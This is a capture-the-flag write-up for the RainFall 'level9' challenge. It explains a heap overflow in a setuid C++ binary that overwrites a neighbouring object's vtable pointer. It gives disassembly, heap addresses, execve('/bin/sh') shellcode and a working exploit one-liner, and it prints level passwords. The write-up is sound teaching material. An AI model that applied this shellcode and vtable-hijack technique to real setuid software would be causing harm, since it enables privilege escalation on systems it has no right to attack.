# level9

| | |
| --- | --- |
| login | `level9` / `c542e581c5ba5162a85f767996e3247ed619ef6c6f7b76a59435545dc6259f8a` (level8's flag) |
| next pass (bonus0) | `f3f0004b6f364cb5a4147e9ef827fa922a4861408845c26b6971ad770d906728` |

First C++ binary of the set, setuid bonus0:

```bash
level9@RainFall:~$ ls -l level9
-rwsr-s---+ 1 bonus0 users 6720 Mar  6  2016 level9
```

Quiet. Bare it just exits, a short argument runs clean and returns something:

```bash
level9@RainFall:~$ ./level9; echo $?
1
level9@RainFall:~$ ./level9 AAAA; echo $?
11
```

No output either way. The `1` is an early bail with no argument; the `11` is the actual return
value with one. Hand it a long argument and it falls over, like someone's minishell choking on a
pair of empty double quotes:

```bash
level9@RainFall:~$ ./level9 $(python -c 'print "A"*200'); echo $?
Segmentation fault (core dumped)
139
```

Overflow smell, except this time the thing I smash isn't a return address.

`main` news up two `N` objects, copies our argument into the first, and returns `(*b) + (*a)`
(that's the `11`: `6 + 5`). The copy and the add are both more interesting than they look (see
`source`):

```
8048617:  call _Znwj        ; a = new N(5)   (operator new, 0x6c = 108 bytes)
8048639:  call _Znwj        ; b = new N(6)
8048677:  call setAnnotation ; a->setAnnotation(argv[1])
...
8048680:  mov eax,[eax]      ; vptr = *b
8048682:  mov edx,[eax]      ; fn   = *vptr
8048693:  call edx           ; b->operator+(*a)
```

`N` has virtual `operator+`/`operator-`, so every object starts with a vtable pointer. The
constructor writes it at offset 0 (vtable `_ZTV1N` at `0x8048840`, `0x8048848` points at its
first entry, `operator+`):

```
80486fc:  mov DWORD PTR [eax],0x8048848   ; a[0]    = vtable
8048708:  mov DWORD PTR [eax+0x68],edx    ; a[0x68] = number
```

So the 108-byte object is `[ vtable ptr | char annotation[100] | int number ]`, annotation
starting at offset 4. And `setAnnotation` is the hole:

```
8048722:  add edx,0x4        ; dst = this + 4  (the inline annotation buffer)
8048733:  call memcpy        ; memcpy(dst, argv[1], strlen(argv[1]))
```

`memcpy` into a 100-byte field, sized by `strlen(argv[1])`, no cap. I decide how many bytes go
in, and the two objects are heap neighbours, so a long enough argument walks out of `a`'s
annotation into `b`. That's the segfault: 200 bytes clobbered `b`'s vtable pointer with
`0x41414141` and the virtual call dereferenced it.

## what's worth smashing

Not a saved return address. The last thing `main` does is the virtual call on `b`: reads `b`'s
vtable pointer, dereferences it for the function, calls it. Three indirections, all poisonable
once I reach `b`'s first four bytes.

`ltrace` hands over the exact addresses, and the box has no heap ASLR so they're stable:

```bash
level9@RainFall:~$ ltrace ./level9 AAAA 2>&1 | grep -E 'Znwj|memcpy'
_Znwj(108, ...) = 0x804a008        <- a
_Znwj(108, ...) = 0x804a078        <- b
memcpy(0x0804a00c, "AAAA", 4)      <- a's annotation
```

`a` is at `0x0804a008`, its annotation at `0x0804a00c`, and `b` at `0x0804a008 + 0x70 =
0x0804a078` (glibc rounds the 108-byte request up to a 0x70 chunk). That's `b`'s vtable pointer,
`0x0804a078 - 0x0804a00c = 0x6c = 108` bytes into the annotation. So byte 108 of the argument
overwrites it.

Now chase what the call does with the bytes I control:

```
vptr = *b              <- our bytes at offset 108
fn   = *vptr           <- one more dereference
call fn
```

Point `b`'s vtable pointer back into our own buffer, at a spot where we've stashed the address of
shellcode, and `call fn` lands on it. The annotation sits at `0x0804a00c`, so the argument is:

- bytes `[0:4]` = `0x0804a010`, the address of the shellcode (which starts right after these four
  bytes).
- bytes `[4:25]` = the shellcode.
- pad to byte 108.
- bytes `[108:112]` = `0x0804a00c`, the annotation's own address.

Then `vptr` becomes `0x0804a00c`, `*vptr` is the pointer parked there (`0x0804a010`), and the call
jumps into the shellcode. The ELF asks for an executable stack (`readelf -l` shows
`GNU_STACK ... RWE`), so the injected bytes run.

## the shell

The binary is setuid bonus0, and that euid rides straight through an `execve`, so a plain 21-byte
`execve("/bin/sh")` is enough:

```
6a 0b 58                 push 0xb; pop eax   ; execve
99 52                    cdq; push edx       ; NULL
68 2f 2f 73 68           push "//sh"
68 2f 62 69 6e           push "/bin"
89 e3 31 c9 cd 80        ebx="/bin//sh"; ecx=0; int 0x80
```

No null bytes, so it survives the `strlen`/`memcpy` copy. Four-byte pointer, 21 bytes of
shellcode, 83 bytes of filler, then the four-byte vtable overwrite:

```bash
level9@RainFall:~$ ./level9 "$(python -c 'print "\x10\xa0\x04\x08" + "\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80" + "A"*83 + "\x0c\xa0\x04\x08"')"
id
uid=2009(level9) gid=2009(level9) euid=2010(bonus0) egid=100(users) groups=2010(bonus0),100(users),2009(level9)
cat /home/user/bonus0/.pass
f3f0004b6f364cb5a4147e9ef827fa922a4861408845c26b6971ad770d906728
```

`euid` is bonus0, so bonus0's pass reads straight out, and that's the end of the main ladder.
`Ressources/exploit.sh` has the one-liner.
